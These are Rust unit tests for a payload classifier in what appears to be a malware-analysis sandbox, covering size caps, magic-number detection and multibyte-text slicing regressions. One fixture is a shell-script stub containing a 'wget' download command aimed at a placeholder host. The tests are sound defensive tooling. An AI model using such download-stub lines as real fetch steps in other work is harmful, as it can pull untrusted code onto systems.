        assert_eq!(capture(&vec![0x80u8; 2 * HEAD_BYTES]).code, "binary");
        assert_eq!(capture(&b"notes\n".repeat(HEAD_BYTES)).code, "text");
    }

    /// Past what is read in full, the class says so instead of guessing.
    #[test]
    fn a_capture_too_large_to_read_is_unclear() {
        let head = vec![b' '; HEAD_BYTES];
        let c = classify_capture(&head, WHOLE_BYTES + 1, || -> std::io::Result<Vec<u8>> { panic!("not read") }).unwrap();
        assert_eq!((c.code.as_str(), c.category.as_str(), c.dynamic), ("unclear", "binary", false));
        // A magic number at the start still decides.
        let mut pe = head.clone();
        pe[..2].copy_from_slice(b"MZ");
        let c = classify_capture(&pe, WHOLE_BYTES + 1, || -> std::io::Result<Vec<u8>> { panic!("not read") }).unwrap();
        assert_eq!(c.code, "pe-exe");
    }

    /// The rest is only read when the head settles nothing.
    #[test]
    fn a_recognised_head_is_not_read_again() {
        let mut data = b"#!/bin/sh\nwget x\n".to_vec();
        data.resize(2 * HEAD_BYTES, b' ');
        let c = classify_capture(&data[..HEAD_BYTES], data.len() as u64, || -> std::io::Result<Vec<u8>> { panic!("not read") }).unwrap();
        assert_eq!(c.code, "shell");
    }

    /// #2118 regression: U+4E00 encodes to 3 bytes, so character boundaries
    /// sit at multiples of three — and byte offset 256 ≡ 1 (mod 3). A file
    /// beginning with enough CJK text (script comments are a common carrier)
    /// used to panic on the fixed-offset slice of the decoded string before
    /// any heuristic ran, taking down the inventory scan, the workbench
    /// analyzers route, and sandbox routing for that sample.
    #[test]
    fn multibyte_text_across_the_256_byte_cut_does_not_panic() {
        let data = "\u{4e00}".repeat(300);
        let classification = classify_payload(data.as_bytes());
        assert_eq!(classification.code, "binary");
    }

    #[test]
    fn multibyte_text_across_the_64k_cut_does_not_panic() {
        // Same defect at the second cap: 'a' * 65535 puts a 3-byte
        // character exactly across offset 65536 (65536 ≡ 1 mod 3).
        let mut data = "a".repeat(65535);
        data.push_str(&"\u{4e00}".repeat(5));
        let classification = classify_payload(data.as_bytes());
        assert_eq!(classification.code, "text");
    }

    #[test]
    fn utf16_decoded_text_split_by_the_byte_cap_still_classifies() {
        // The UTF-16LE BOM path decodes to UTF-8 inside normalized_text, so
        // the byte cap cuts already-decoded bytes; a split character must
        // come back as replacement text via from_utf8_lossy, not a panic.
        let mut units = vec![0xff, 0xfe];
        for _ in 0..40000 {
            units.extend_from_slice(&0x4e00u16.to_le_bytes());
        }
        let classification = classify_payload(&units);
        assert_eq!(classification.code, "binary");
    }

    #[test]
    fn capped_prefix_cuts_at_boundaries_without_losing_more_than_one_char() {
        assert_eq!(capped_prefix("abcde", 3), "abc");
        // Walks back to the nearest boundary rather than panicking.
        assert_eq!(capped_prefix("a\u{4e00}b", 2), "a");
        assert_eq!(capped_prefix("a\u{4e00}b", 4), "a\u{4e00}");
        // Under the cap is a no-op; over-long ASCII loses nothing.
        assert_eq!(capped_prefix("", 256), "");
        assert_eq!(capped_prefix("ab", 100), "ab");
    }
}
